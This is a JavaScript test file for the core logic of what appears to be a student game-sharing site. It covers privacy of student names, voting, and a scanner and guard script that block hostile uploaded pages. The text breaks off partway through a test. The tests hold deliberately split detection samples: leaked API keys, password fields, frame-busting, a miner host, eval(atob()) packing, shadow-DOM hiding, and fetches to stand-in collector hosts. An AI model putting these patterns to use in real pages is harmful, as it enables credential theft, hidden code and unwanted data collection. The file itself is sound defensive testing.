// 核心邏輯的測試（不需要模擬器）：node --test tests/core.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';
import C from '../web/js/core.js';

test('編號補零', () => {
  assert.equal(C.padId(7), '007');
  assert.equal(C.padId(123), '123');
  assert.equal(C.padId(1234), '1234');
});

test('從檔案取名稱與簡介', () => {
  const html = '<html><head><title> 恐龍 &amp; 跑酷\n</title><meta name="description" content="跳過仙人掌"></head></html>';
  assert.equal(C.extractTitle(html), '恐龍 & 跑酷');
  assert.equal(C.extractDescription(html), '跳過仙人掌');
  assert.equal(C.extractTitle('<p>x</p>'), '');
  // 故意做出來的檔案：幾十萬個沒有結尾的標籤。以前比對時間會跟著檔案大小的平方成長，選檔案的那一頁會卡死
  const t0 = Date.now();
  assert.equal(C.extractTitle('<title'.repeat(800000)), '');
  assert.equal(C.extractTitle('<title>'.repeat(700000)), '');
  assert.equal(C.extractDescription('<meta '.repeat(800000)), '');
  assert.equal(C.extractDescription('<meta name="description" '.repeat(200000)), '');
  assert.ok(Date.now() - t0 < 3000, '惡意檔案也要很快比對完，實際花了 ' + (Date.now() - t0) + ' 毫秒');
  assert.equal(C.extractTitle('<title>換\n行　和   空白</title>'), '換 行 和 空白');
});

test('檢查作品：外部網站與是否像網頁', () => {
  const a = C.analyze('<html><script src="https://cdn.tailwindcss.com/x.js"></script><svg xmlns="http://www.w3.org/2000/svg"></svg></html>');
  assert.deepEqual(a.hosts, ['cdn.tailwindcss.com']);
  assert.equal(a.looksLikeHtml, true);
  assert.equal(C.analyze('只是一段文字').looksLikeHtml, false);
});

test('文字解碼：UTF-8 正常，Big5 的舊檔案不會變亂碼', () => {
  assert.equal(C.decodeHtml(new TextEncoder().encode('遊戲大廳')), '遊戲大廳');
  assert.equal(C.decodeHtml(new Uint8Array([0xB9, 0x43, 0xC0, 0xB8])), '遊戲');   // Big5 的「遊戲」
});

test('作者顯示：選暱稱只給暱稱，選本名才給姓名', () => {
  assert.equal(C.displayAuthor({ mode: 'real', name: '王小明', nick: '小明' }), '王小明');
  assert.equal(C.displayAuthor({ mode: 'nick', name: '王小明', nick: '小明' }), '小明');
  assert.equal(C.displayAuthor({ mode: 'nick', name: '王小明', nick: '' }), '');
});

test('資料檢查', () => {
  const ok = { title: '遊戲', desc: '', cls: '資一甲', seat: 5, name: '王小明', mode: 'nick', nick: '小明' };
  assert.deepEqual(C.checkEntry(ok), []);
  assert.deepEqual(C.checkEntry({ ...ok, mode: 'real', nick: '' }), []);
  assert.equal(C.checkEntry({ ...ok, title: ' ' }).length, 1);
  assert.equal(C.checkEntry({ ...ok, title: 'x'.repeat(61) }).length, 1);
  assert.equal(C.checkEntry({ ...ok, seat: 0 }).length, 1);
  assert.equal(C.checkEntry({ ...ok, seat: 1.5 }).length, 1);
  assert.equal(C.checkEntry({ ...ok, seat: '' }).length, 1);
  assert.equal(C.checkEntry({ ...ok, name: '' }).length, 1);
  assert.equal(C.checkEntry({ ...ok, nick: '' }).length, 1);
  assert.equal(C.checkEntry({ ...ok, mode: 'anon' }).length, 1);
  assert.equal(C.checkEntry({ ...ok, cls: '' }).length, 1);
});

const GAMES = [
  { id: '002', title: '乙', cls: '資一甲', seat: 4, name: '陳小華', mode: 'real', nick: '', online: true, size: 10, chunks: 1, enc: 'gzip', rev: 2 },
  { id: '001', title: '甲', cls: '資一乙', seat: 3, name: '王小明', mode: 'nick', nick: '小明', online: true, size: 20, chunks: 1, enc: 'raw', rev: 1 },
  { id: '003', title: '丙', cls: '資一甲', seat: 9, name: '林小美', mode: 'nick', nick: '小美', online: false },
];

test('公開清單：只放上架中的作品，而且不含姓名座號', () => {
  const s = C.buildSite({}, GAMES, '2026-12-29');
  assert.deepEqual(s.ids, ['001', '002']);
  assert.deepEqual(s.games.map((g) => g.author), ['小明', '陳小華']);
  assert.deepEqual(s.games.map((g) => g.cls), ['資一乙', '資一甲']);
  const text = JSON.stringify(s);
  assert.ok(!text.includes('王小明'), '選暱稱的學生，本名不能出現在公開清單');
  assert.ok(!text.includes('林小美') && !text.includes('小美'), '下架的作品不能出現');
  assert.ok(!text.includes('seat') && !text.includes('"name"'), '座號與姓名欄位不能出現');
  assert.equal(s.mask, 'none');
  assert.equal(s.sort, 'random');
  assert.deepEqual(s.voting, { open: false, round: 'r1', max: 3, show: false, results: {}, voters: 0 });
});

test('公開清單：遮蔽時連資料都不放', () => {
  const a = C.buildSite({ mask: 'author' }, GAMES);
  assert.deepEqual(a.games.map((g) => g.author), ['', '']);
  assert.deepEqual(a.games.map((g) => g.cls), ['資一乙', '資一甲']);
  assert.ok(!JSON.stringify(a).includes('陳小華'));
  const b = C.buildSite({ mask: 'all' }, GAMES);
  assert.deepEqual(b.games.map((g) => g.cls), ['', '']);
  assert.ok(!JSON.stringify(b).includes('資一'));
  assert.equal(C.buildSite({ mask: '亂填', sort: '亂填' }, GAMES).mask, 'none');
});

test('公開清單：投票設定與公布的票數', () => {
  const s = C.buildSite({ voting: { open: true, round: 'r5', max: 99, show: true, results: { '001': 3, '003': 9 }, voters: 4 } }, GAMES);
  assert.equal(s.voting.open, true);
  assert.equal(s.voting.round, 'r5');
  assert.equal(s.voting.max, 10, '每人票數上限 10');
  assert.deepEqual(s.voting.results, { '001': 3 }, '下架作品的票數不公布');
  assert.equal(s.voting.voters, 4);
  const hidden = C.buildSite({ voting: { show: false, results: { '001': 3 }, voters: 4 } }, GAMES);
  assert.deepEqual(hidden.voting.results, {}, '沒公布時票數不能寫進公開清單');
  assert.equal(hidden.voting.voters, 0);
});

test('公開清單：只換掉有變動的那幾筆，結果和整份重算一樣', () => {
  const full = (g) => Object.assign({ desc: '', size: 5, chunks: 1, enc: 'raw', rev: 1, added: 'a', updated: 'u' }, g);
  const base = GAMES.map(full);
  const added = full({ id: '004', title: '丁', cls: '資一丙', seat: 1, name: '張小花', mode: 'real', nick: '', online: true });
  const steps = [
    { name: '新上架一個', games: base.concat([added]), changes: [{ id: '004', game: added }] },
    { name: '改名', games: base.map((g) => g.id === '001' ? Object.assign({}, g, { title: '甲改', updated: 'u2' }) : g) },
    { name: '下架', games: base.map((g) => g.id === '002' ? Object.assign({}, g, { online: false }) : g) },
    { name: '刪除', games: base.filter((g) => g.id !== '001'), changes: [{ id: '001', game: null }] },
    { name: '把下架的重新上架', games: base.map((g) => g.id === '003' ? Object.assign({}, g, { online: true }) : g) },
    { name: '一次動兩個', games: base.filter((g) => g.id !== '002').concat([added]), changes: [{ id: '002', game: null }, { id: '004', game: added }] },
    { name: '只改設定', games: base, changes: [] },
  ];
  for (const mask of ['none', 'author', 'all']) {
    const settings = { mask, sort: 'title', voting: { open: true, round: 'r2', max: 5, show: true, results: { '001': 3, '002': 1 }, voters: 4 } };
    const before = C.buildSite(settings, base, 't0');
    for (const step of steps) {
      // 沒有另外指定的話，變動的就是內容和原本不一樣的那一個
      const changes = step.changes || step.games.filter((g, i) => g !== base[i]).map((g) => ({ id: g.id, game: g }));
      assert.deepEqual(C.patchSite(before, settings, changes, 't1'), C.buildSite(settings, step.games, 't1'), mask + '：' + step.name);
    }
  }
  // 下架的作品，公布的票數也要跟著拿掉
  const voted = { voting: { show: true, results: { '001': 3, '002': 1 }, voters: 4 } };
  const off = C.patchSite(C.buildSite(voted, base), voted, [{ id: '002', game: Object.assign({}, base[0], { online: false }) }]);
  assert.deepEqual(off.voting.results, { '001': 3 });
  // 還沒有公開清單時
  assert.deepEqual(C.patchSite(null, {}, [{ id: '004', game: added }], 't').ids, ['004']);
  assert.deepEqual(C.patchSite(undefined, {}, [], 't').games, []);
});

test('公開清單：換掉一筆時，新的那一筆一樣不含姓名座號，遮蔽方式也照套', () => {
  const g = { id: '009', title: '新的', cls: '資一丁', seat: 7, name: '李大同', mode: 'nick', nick: '大同', online: true };
  const open = C.patchSite(C.buildSite({}, GAMES), {}, [{ id: '009', game: g }]);
  assert.equal(open.games.find((x) => x.id === '009').author, '大同');
  assert.ok(!JSON.stringify(open).includes('李大同') && !JSON.stringify(open).includes('seat'));
  const masked = C.patchSite(C.buildSite({ mask: 'all' }, GAMES), { mask: 'all' }, [{ id: '009', game: g }]);
  assert.ok(!JSON.stringify(masked).includes('大同') && !JSON.stringify(masked).includes('資一'));
  // 改成遮得更多：留下來的舊資料也要一起遮掉，不能只處理有變動的那一筆
  const tighter = C.patchSite(C.buildSite({}, GAMES), { mask: 'all' }, []);
  assert.deepEqual(tighter.games.map((x) => [x.author, x.cls]), [['', ''], ['', '']]);
  assert.deepEqual(C.patchSite(C.buildSite({}, GAMES), { mask: 'author' }, []).games.map((x) => [x.author, x.cls]), [['', '資一乙'], ['', '資一甲']]);
  // 清單裡多出來的欄位不會被原封不動帶到新的清單
  const dirty = C.buildSite({}, GAMES);
  dirty.games[0].name = '王小明';
  assert.ok(!JSON.stringify(C.patchSite(dirty, {}, [])).includes('王小明'));
});

test('公開清單：比對兩份清單列出的作品是不是一樣', () => {
  const a = C.buildSite({}, GAMES, 't1');
  assert.ok(C.sameGames(a, C.buildSite({ sort: 'title', voting: { open: true } }, GAMES, 't2')), '設定和更新時間不同不算');
  assert.ok(!C.sameGames(a, C.buildSite({}, GAMES.slice(0, 1))), '少一個');
  assert.ok(!C.sameGames(a, C.buildSite({}, GAMES.map((g) => g.id === '001' ? Object.assign({}, g, { title: '改' }) : g))), '名稱不同');
  assert.ok(!C.sameGames(a, C.buildSite({ mask: 'author' }, GAMES)), '遮蔽方式不同，作者欄就不同');
  assert.ok(!C.sameGames(a, C.buildSite({}, GAMES.map((g) => Object.assign({}, g, { online: true })))), '多一個');
  assert.ok(C.sameGames(null, { games: [] }) && C.sameGames({}, undefined));
});

test('排序：亂數每個種子不同但固定，依名稱照筆畫，公布結果時依票數', () => {
  const list = Array.from({ length: 12 }, (_, i) => ({ id: C.padId(i + 1), title: '作品' + i }));
  const order = (seed, site = {}) => C.sortGames(list, site, seed).map((g) => g.id).join(',');
  assert.equal(order('a'), order('a'));
  const seen = new Set(Array.from({ length: 30 }, (_, i) => order('seed' + i)));
  assert.ok(seen.size > 25, '不同訪客看到的順序應該不同');
  // 中文依筆畫排：一（1 畫）、二（2 畫）、三（3 畫）
  const t = C.sortGames([{ id: '1', title: '三' }, { id: '2', title: '一' }, { id: '3', title: '二' }], { sort: 'title' }, 'x');
  assert.deepEqual(t.map((g) => g.title), ['一', '二', '三']);
  const v = C.sortGames([{ id: '1', title: '一' }, { id: '2', title: '二' }, { id: '3', title: '三' }],
    { sort: 'title', voting: { show: true, results: { '3': 5, '2': 5, '1': 1 } } }, 'x');
  assert.deepEqual(v.map((g) => g.id), ['2', '3', '1'], '票數相同時照老師設定的排序');
});

test('代碼：只用不易看錯的字元，而且每個字元機率一樣', () => {
  assert.equal(C.CODE_ALPHABET.length, 31);
  for (const ch of '01ILO') assert.ok(!C.CODE_ALPHABET.includes(ch));
  let i = 0;
  const seq = [255, 250, 248, 0, 30, 31, 247, 5, 100];           // 248 以上要丟掉；其餘取除以 31 的餘數
  const code = C.generateCode(6, () => seq[i++]);
  assert.equal(code, '2Z2Z79');
  assert.equal(i, 9);
  const counts = {};
  let n = 0;
  const rnd = () => (n = (n * 1103515245 + 12345) >>> 0, (n >>> 16) & 255);
  const many = C.generateCode(31000, rnd);
  for (const ch of many) counts[ch] = (counts[ch] || 0) + 1;
  assert.equal(Object.keys(counts).length, 31);
  for (const ch of Object.keys(counts)) assert.ok(counts[ch] > 800 && counts[ch] < 1200, ch + ' 出現 ' + counts[ch] + ' 次');
});

test('代碼：輸入時不分大小寫，空白與連字號都可以', () => {
  assert.equal(C.normalizeCode(' k7m-2xq '), 'K7M2XQ');
  assert.equal(C.normalizeCode('K7M 2XQ'), 'K7M2XQ');
  assert.equal(C.normalizeCode(null), '');
  assert.equal(C.normalizeCode('../x/y'), 'XY');
  assert.equal(C.formatCode('K7M2XQ'), 'K7M-2XQ');
  assert.equal(C.formatCode('ABCDEFGH'), 'ABCD-EFGH');
  assert.equal(C.normalizeCode(C.formatCode('ABCDEFGH')), 'ABCDEFGH');
});

test('切塊與接回', () => {
  const u8 = new Uint8Array(2500).map((_, i) => i % 251);
  const parts = C.splitChunks(u8, 1000);
  assert.deepEqual(parts.map((p) => p.length), [1000, 1000, 500]);
  assert.deepEqual(C.joinChunks(parts), u8);
  assert.equal(C.splitChunks(new Uint8Array(1000), 1000).length, 1);
  assert.equal(C.splitChunks(new Uint8Array(0), 1000).length, 1);
  assert.equal(Math.ceil(C.LIMITS.fileBytes / C.LIMITS.chunkBytes), C.LIMITS.maxChunks, '5 MB 的檔案要剛好放得進塊數上限');
});

test('計票：只算這一輪、上架中的作品，同一張票重複的不重算', () => {
  const ballots = [
    { round: 'r2', games: ['001', '002'] },
    { round: 'r2', games: ['001', '001'] },
    { round: 'r2', games: [] },
    { round: 'r1', games: ['002'] },
    { round: 'r2', games: ['999'] },
    null, { round: 'r2' },
  ];
  assert.deepEqual(C.tallyVotes(ballots, 'r2', ['001', '002']), { counts: { '001': 2, '002': 1 }, voters: 2 });
  assert.deepEqual(C.tallyVotes([], 'r2', ['001']), { counts: {}, voters: 0 });
  // 每張票最多算 max 票（老師中途把每人票數調低時，之前投超過的不多算）：只算先投的、而且還在架上的
  const over = [{ round: 'r2', games: ['009', '001', '001', '002', '003'] }, { round: 'r2', games: ['003'] }];
  assert.deepEqual(C.tallyVotes(over, 'r2', ['001', '002', '003'], 2), { counts: { '001': 1, '002': 1, '003': 1 }, voters: 2 });
  assert.deepEqual(C.tallyVotes(over, 'r2', ['001', '002', '003'], 0), { counts: {}, voters: 0 });
  assert.deepEqual(C.tallyVotes(over, 'r2', ['001', '002', '003']), { counts: { '001': 1, '002': 1, '003': 2 }, voters: 2 });
});

// ───────── 作品檢查 ─────────
// 注意：這個檔案裡的「壞東西」範例都故意把字串拆開寫。
// 整串寫出來的話，防毒軟體會把這個測試檔當成真的惡意程式刪掉。

test('外部網站：完整網址、跳脫過的網址、省略 https: 的寫法都找得到', () => {
  const html = [
    '<script src="https://CDN.jsdelivr.net/npm/x"></script>',
    '<svg xmlns="http://www.w3.org/2000/svg"></svg>',           // 命名空間，不是連線
    'fetch("https:\\/\\/api.example.org\\/v1")',                  // JSON 裡跳脫過的斜線
    'new WebSocket("wss://ws.example.org/room")',
    '<img src="//img.example.net/a.png">',
    'background:url(//bg.example.net/b.png)',
    '參考 https://docs.example.com. 這句結尾的句點不算',
    'http://192.168.1.10/x 和 https://localhost/y 不是網域',
  ].join('\n');
  assert.deepEqual(C.findHosts(html), ['api.example.org', 'bg.example.net', 'cdn.jsdelivr.net', 'docs.example.com', 'img.example.net', 'ws.example.org']);
  assert.deepEqual(C.findHosts('var s = "http" + "s://hidden.example.org/x";'), [], '拼出來的網址找不到，執行時會被擋下');
});

test('連線限制：只放行找到的網站，其餘一律不准', () => {
  const none = C.gamePolicy([]);
  assert.ok(none.startsWith("default-src 'none'"));
  assert.ok(none.includes("script-src 'unsafe-inline' 'unsafe-eval' blob: data:;"), '程式只能是檔案裡寫的');
  assert.ok(none.includes('connect-src data: blob:;'), '沒有列出網站時，不能對外連線');
  for (const d of ["frame-src 'none'", "object-src 'none'", "form-action 'none'", "base-uri 'none'"]) assert.ok(none.includes(d), d);
  assert.ok(!/https?:|wss?:/.test(none));
  const some = C.gamePolicy(['a.example.org']);
  assert.ok(some.includes('img-src data: blob: https://a.example.org;'));
  assert.ok(some.includes('connect-src data: blob: https://a.example.org wss://a.example.org;'));
  assert.ok(!some.includes('*'), '不能有萬用字元');
});

const page = (body) => '<!doctype html><html><head><title>t</title></head><body>' + body + '</body></html>';
const codes = (html) => C.scan(html).block.map((b) => b.code);

test('規則式檢查：金鑰', () => {
  assert.deepEqual(codes(page('<script>const KEY = "AI' + 'za' + 'Sy' + 'A'.repeat(33) + '";</script>')), ['key']);
  assert.deepEqual(codes(page('<script>const k = "s' + 'k-' + 'aB3'.repeat(16) + '";</script>')), ['key']);
  assert.deepEqual(codes(page('-----BEGIN PRIV' + 'ATE KEY-----')), ['key']);
  assert.deepEqual(codes(page('<script>t = "gh' + 'p_' + 'a1B2'.repeat(9) + '"</script>')), ['key']);
  // 不是金鑰的：內嵌圖片的資料剛好出現同樣的字、很長的樣式名稱
  assert.deepEqual(codes(page('<img src="data:image/png;base64,' + 'QUJD'.repeat(50) + 'AI' + 'za' + 'QUJD'.repeat(20) + '">')), []);
  assert.deepEqual(codes(page('<div class="sk-folding-cube-wrapper-with-a-very-long-name"></div>')), []);
  assert.deepEqual(codes(page('<p>task-' + 'aB3'.repeat(16) + '</p>')), []);
});

test('規則式檢查：密碼欄、帶走頁面、WebRTC、挖礦、下載執行檔、藏起來的程式', () => {
  assert.deepEqual(codes(page('<input type="password">')), ['password']);
  assert.deepEqual(codes(page('<input TYPE=password>')), ['password']);
  assert.deepEqual(codes(page('<script>h("input",{type:"password"})</script>')), ['password']);
  assert.deepEqual(codes(page('<script>i.setAttribute("type", "password")</script>')), ['password']);
  assert.deepEqual(codes(page('<style>input[type="password"]{color:red}</style>')), [], '樣式選擇器不算');
  assert.deepEqual(codes(page('<script>var o={password:!0,text:!0}</script>')), []);

  assert.deepEqual(codes(page('<script>top.location = "https://example.com"</script>')), ['top']);
  assert.deepEqual(codes(page('<script>window.parent.location.href="https://example.com"</script>')), ['top']);
  assert.deepEqual(codes(page('<script>parent.location.replace(u)</script>')), ['top']);
  assert.deepEqual(codes(page('<script>if (top.location == self.location) go(); enemy.parent.location = p; parent.postMessage(1, "*");</script>')), [], '比較、別的物件的屬性、傳訊息都不算');

  assert.deepEqual(codes(page('<script>new RTCPeerConnection()</script>')), ['webrtc']);
  assert.deepEqual(codes(page('<script src="https://coin' + 'hive.example.org/lib/m.js"></script>')), ['miner']);
  assert.deepEqual(codes(page('<div><template shadowrootmode="closed"><iframe srcdoc="x"></iframe></template></div>')), ['shadow']);
  assert.deepEqual(codes(page('<div><TEMPLATE data-x=">" class="a" ShadowRootMode\n= open><p>x</p></template></div>')), ['shadow'], '標籤裡塞了別的東西、大小寫混用、等號前換行，一樣認得出來');
  assert.deepEqual(codes(page('<template id="card"><p>一般的樣板</p></template><script>const shadowRoot = el.attachShadow({mode:"open"}); q("template[shadowrootmode]")</script>')), [], '一般的樣板、用程式建立的 shadow root 都不算');
  assert.deepEqual(codes(page('<a href="https://x.example.org/setup.e' + 'xe">下載</a>')), ['download']);
  assert.deepEqual(codes(page('<a download="game.b' + 'at" href="data:text/plain,hi">下載</a>')), ['download']);
  assert.deepEqual(codes(page('<a download="score.txt" href="data:text/plain,hi">存成文字檔</a>')), []);
  assert.deepEqual(codes(page('<script>ev' + 'al(at' + 'ob("YWJj"))</script>')), ['packed']);
  assert.deepEqual(codes(page('<script>new Func' + 'tion(at' + 'ob(x))()</script>')), ['packed']);
  assert.deepEqual(codes(page('<script>var img = atob(data); var n = eval("1+1"); setTimeout(tick, 16)</script>')), [], '只是用到 atob 或 eval 不算');
});

test('規則式檢查：提醒事項不擋上架；一般作品什麼都不會出現', () => {
  const r = C.scan(page('<iframe src="https://www.youtube.com/embed/x"></iframe><script>navigator.mediaDevices.getUserMedia({video:true})</script>'));
  assert.deepEqual(r.block, []);
  assert.deepEqual(r.warn.map((w) => w.code), ['frames', 'sensor']);
  assert.deepEqual(r.unknown, ['www.youtube.com']);
  for (const f of ['a.html', 'a2.html', 'b.html']) {
    const g = C.scan(readFileSync(new URL('./fixtures/' + f, import.meta.url), 'utf8'));
    assert.deepEqual([g.block, g.warn, g.hosts], [[], [], []], f);
  }
  const libs = C.scan(page('<script src="https://cdn.tailwindcss.com"></script><link href="https://fonts.googleapis.com/css2" rel="stylesheet">'));
  assert.deepEqual([libs.known, libs.unknown], [['cdn.tailwindcss.com', 'fonts.googleapis.com'], []]);
  const many = C.scan(page(Array.from({ length: C.LIMITS.hosts + 1 }, (_, i) => 'https://h' + i + '.example.org/').join(' ')));
  assert.deepEqual(many.block.map((b) => b.code), ['hosts']);
});

test('檢查結果：規則和試跑合起來，任何一項不行就是不行', () => {
  const clean = C.scan(page('<p>hi</p>'));
  assert.deepEqual(C.judge(clean, { flags: [], net: [] }), { ok: true, block: [], warn: [], net: '', hosts: [], known: [], unknown: [] });
  const frozen = C.judge(clean, { flags: ['frozen'], net: [] });
  assert.equal(frozen.ok, false);
  assert.ok(frozen.block[0].includes('卡住'));
  const sneak = C.judge(clean, { flags: [], net: ['evil.example.org'] });
  assert.equal(sneak.ok, false);
  assert.ok(sneak.block[0].includes('evil.example.org'));
  assert.equal(C.judge(clean, { flags: ['navigate'], net: [] }).ok, false);
  const noisy = C.judge(clean, { flags: ['dialogs'], net: [] });
  assert.equal(noisy.ok, true, '對話框很多只提醒，不擋（猜數字這類用對話框問答的作品是正常的）');
  assert.equal(noisy.warn.length, 1);
  const hosts = C.judge(C.scan(page('<img src="https://img.example.org/a.png">')), { flags: [], net: [] });
  assert.equal(hosts.ok, true);
  assert.deepEqual(hosts.unknown, ['img.example.org']);
  assert.deepEqual(hosts.warn, [], '會連到哪些網站另外放，不混在其他提醒裡');
  assert.ok(hosts.net.includes('會連到 1 個外部網站：img.example.org。'));
  // 網站一律全部列出。只列前幾個的話，多放幾個常見的程式庫來源，就能把真正要連的那一個擠到看不見
  const crowd = C.judge(C.scan(page(C.HOST_KNOWN.map((h) => '<script src="https://' + h + '/x.js"></script>').join('') +
    '<script>fetch("https://zz-collect.example.org/c")</script>')), { flags: [], net: [] });
  assert.deepEqual(crowd.unknown, ['zz-collect.example.org']);
  assert.equal(crowd.known.length, C.HOST_KNOWN.length);
  assert.ok(crowd.net.includes('會連到 1 個外部網站：zz-collect.example.org。'), crowd.net);
  for (const h of C.HOST_KNOWN) assert.ok(crowd.net.includes(h), h);
  const libsOnly = C.judge(C.scan(page('<script src="https://cdn.tailwindcss.com"></script>')), null);
  assert.deepEqual([libsOnly.unknown, libsOnly.net], [[], '會用到常見的程式庫或字型來源（cdn.tailwindcss.com），試玩時需要網路。']);
  assert.equal(C.judge(C.scan(page('<input type="password">')), null).ok, false, '規則式檢查就不行的，不用試跑也是不行');
});

// ───────── 守門程式 ─────────

// 用假的視窗物件執行守門程式
function runGuard(opts = {}) {
  const sent = [];        // 一般訊息：只有一開始打招呼的那一則
  const fast = [];        // 專用通道：之後所有的訊息
  const timers = [];
  const listeners = {};
  const dialogs = [];
  const ports = [];
  const frames = [];      // 頁面上的內嵌網頁
  const links = [];       // 頁面上的 link 元素
  const removed = [];
  const clock = { t: null, now: () => (clock.t == null ? Date.now() : clock.t) };   // 測試可以用 clock.t 指定現在幾點
  function MessageChannel() {
    this.port1 = { postMessage: (m) => fast.push(JSON.parse(JSON.stringify(m))) };
    this.port2 = { name: '交給外層的那一端' };
    ports.push(this.port2);
  }
  function Element() {}
  Element.prototype.remove = function () {
    removed.push(this);
    for (const list of [frames, links]) { const i = list.indexOf(this); if (i >= 0) list.splice(i, 1); }
  };
  Element.prototype.getAttribute = function (name) { return this.attrs ? this.attrs[name] : null; };
  Element.prototype.querySelectorAll = () => [];
  const make = (attrs, extra) => Object.assign(new Element(), { attrs: attrs || {} }, extra);
  const wrote = [];       // document.write 實際寫出去的內容
  const parsed = [];      // 交給 setHTML 這一類功能處理的內容
  function Document() {}
  Document.prototype.write = function (...a) { wrote.push(a.join('')); };
  Document.prototype.writeln = function (...a) { wrote.push(a.join('') + '\n'); };
  Document.parseHTMLUnsafe = (html) => { parsed.push(['parseHTMLUnsafe', html]); return 'doc'; };
  Document.parseHTML = (html, o) => { parsed.push(['parseHTML', html, o]); return 'doc'; };
  Element.prototype.setHTMLUnsafe = function (html) { parsed.push(['setHTMLUnsafe', html]); };
  Element.prototype.setHTML = function (html, o) { parsed.push(['setHTML', html, o]); };
  const win = {
    Element, Document,
    parent: { postMessage: (m, o, transfer) => sent.push({ m: JSON.parse(JSON.stringify(m)), o, transfer }) },
    setInterval: (fn, ms) => { timers.push({ fn, ms }); return 4242; },
    clearInterval: (id) => { win.cleared = (win.cleared || []).concat(id); },
    clearTimeout: (id) => { win.cleared = (win.cleared || []).concat(id); },
    alert: (t) => { dialogs.push(['alert', t]); },
    confirm: (t) => { dialogs.push(['confirm', t]); return false; },
    prompt: (t) => { dialogs.push(['prompt', t]); return '真的答案'; },
    RTCPeerConnection: function () {},
  };
  // 和真的瀏覽器一樣：內嵌網頁的數量是算出來的，作品可以用自己的值把它蓋掉
  Object.defineProperty(win, 'length', { configurable: true, get: () => frames.length });
  const doc = {
    nodeType: 9,
    addEventListener: (t, fn) => { listeners[t] = fn; },
    // 藏起來的內嵌網頁（hidden）找不到，但數量還是算得到
    querySelectorAll: (sel) => (sel.startsWith('link') ? links.slice() : frames.filter((f) => !f.hidden)),
  };
  const sandbox = { window: win, document: doc, Promise, Object, String, JSON, Date: clock, Error, Array };
  if (!opts.old) sandbox.MessageChannel = MessageChannel;
  vm.runInNewContext(C.guardScript({ id: '007', saved: opts.saved, origin: 'https://example.test', trial: opts.trial, key: 'k-123', hosts: opts.hosts }), sandbox);
  return {
    win, sent, fast, ports, timers, listeners, dialogs, frames, links, removed, clock, make, Element, Document, wrote, parsed,
    ls: win.localStorage, ss: win.sessionStorage, of: (kind) => fast.filter((m) => m.arcade === kind),
  };
}

test('守門程式：帶著暗號打招呼，之後所有訊息只走專用通道；作品清不掉報平安的計時器', () => {
  const g = runGuard();
  assert.equal(g.sent.length, 1, '一般訊息只有打招呼這一則');
  assert.deepEqual([g.sent[0].m, g.sent[0].o], [{ arcade: 'hello', k: 'k-123' }, 'https://example.test'], '帶著暗號，而且只送給大廳自己的網址');
  assert.ok(g.sent[0].transfer.length === 1 && g.sent[0].transfer[0] === g.ports[0], '打招呼的同時交出專用通道');
  assert.equal(g.timers.length, 1);
  assert.equal(g.timers[0].ms, 1000);
  g.timers[0].fn();
  assert.deepEqual(g.fast, [{ arcade: 'beat' }], '心跳走專用通道');
  assert.equal(g.sent.length, 1, '心跳不走一般訊息：一般訊息作品自己也送得出來，外層不認');
  // 沒有專用通道的瀏覽器：什麼都不送（外層收不到招呼，會把作品停掉，而不是改用作品假冒得了的管道）
  const old = runGuard({ old: true });
  old.timers[0].fn();
  assert.deepEqual([old.sent, old.fast], [[], []]);

  g.win.clearInterval(4242);
  g.win.clearTimeout(4242);
  g.win.clearInterval('4242');
  g.win.clearTimeout({ valueOf: () => 4242 });
  assert.equal(g.win.cleared, undefined, '報平安的計時器不能被清掉，編號換個寫法也一樣');
  g.win.clearInterval(7);
  g.win.clearTimeout('8');
  assert.deepEqual(g.win.cleared, [7, 8], '作品自己的計時器照常可以清');
  assert.equal(runGuard({ trial: true }).timers[0].ms, 500, '試跑時報得更密');
});

test('守門程式：拿掉 WebRTC，回報被擋下的連線', () => {
  const g = runGuard();
  assert.equal(g.win.RTCPeerConnection, undefined);
  assert.throws(() => { 'use strict'; g.win.RTCPeerConnection = function () {}; }, TypeError, '拿掉之後放不回去');
  g.listeners.securitypolicyviolation({ blockedURI: 'https://Evil.example.org/collect?x=1' });
  g.listeners.securitypolicyviolation({ blockedURI: 'https://evil.example.org/again' });
  g.listeners.securitypolicyviolation({ blockedURI: 'inline' });
  g.listeners.securitypolicyviolation({ blockedURI: 'wss://ws.example.org' });
  assert.deepEqual(g.of('flag'), [{ arcade: 'flag', code: 'net', detail: 'evil.example.org' }, { arcade: 'flag', code: 'net', detail: 'ws.example.org' }], '同一個網站只報一次');
  assert.equal(g.sent.length, 1, '回報也只走專用通道');
});

test('守門程式：內嵌的網頁一律拿掉；作品把「移除」和「數量」換成假的也沒用', () => {
  const g = runGuard();
  const f1 = g.make(), f2 = g.make();
  g.frames.push(f1, f2);
  // 作品動的手腳：讓這個元素的「移除」什麼都不做、讓整個環境的「移除」失效、讓內嵌網頁的數量看起來是零
  f1.remove = () => {};
  g.Element.prototype.remove = () => {};
  Object.defineProperty(g.win, 'length', { configurable: true, value: 0 });
  g.timers[0].fn();
  assert.deepEqual(g.removed, [f1, f2], '用的是一開始留下來的那一份功能');
  assert.deepEqual(g.of('flag'), [], '都拿掉了就不用回報');

  // 藏在找不到的地方（例如網頁原始碼裡直接寫好的封閉區塊）：拿不掉，但數得到，回報給外層把作品停掉
  const h = runGuard();
  h.frames.push(h.make(null, { hidden: true }));
  Object.defineProperty(h.win, 'length', { configurable: true, value: 0 });
  h.timers[0].fn();
  h.timers[0].fn();
  assert.deepEqual(h.of('flag'), [{ arcade: 'flag', code: 'frames', detail: '' }]);
});

test('守門程式：執行時寫出「宣告式 shadow DOM」會被中斷並回報（內嵌的網頁藏在裡面的話，這裡看不到）', () => {
  const g = runGuard();
  const d = new g.Document();
  d.write('<p>一般的', '內容</p>');
  d.writeln('<div class="shadow">陰影</div>');
  assert.deepEqual(g.wrote, ['<p>一般的內容</p>', '<div class="shadow">陰影</div>\n'], '一般的內容照常寫出去');
  assert.deepEqual(g.of('flag'), []);
  // 拆成好幾次寫、大小寫混用，一樣認得出來
  d.write('<div><template SHADOW');
  assert.throws(() => d.write('RootMode="closed"><iframe></iframe></template></div>'), /shadow DOM/);
  assert.equal(g.wrote.length, 3, '被認出來的那一次沒有寫出去');
  assert.deepEqual(g.of('flag'), [{ arcade: 'flag', code: 'frames', detail: '' }]);
  // 參數是物件時只轉成文字一次：不能第一次給無害的內容騙過檢查，真正寫出去時再給別的
  const h = runGuard();
  let asked = 0;
  const twoFaced = () => ({ toString: () => (asked++ ? '<template shadowrootmode="open">' : '<p>無害</p>') });
  new h.Document().write(twoFaced());
  assert.deepEqual([h.wrote, asked], [['<p>無害</p>'], 1]);
  // 其他會照這種寫法建立 shadow root 的入口也一樣：一般內容照常處理（連同其他參數），有這種寫法就中斷並回報
  const el = h.make();
  asked = 0;
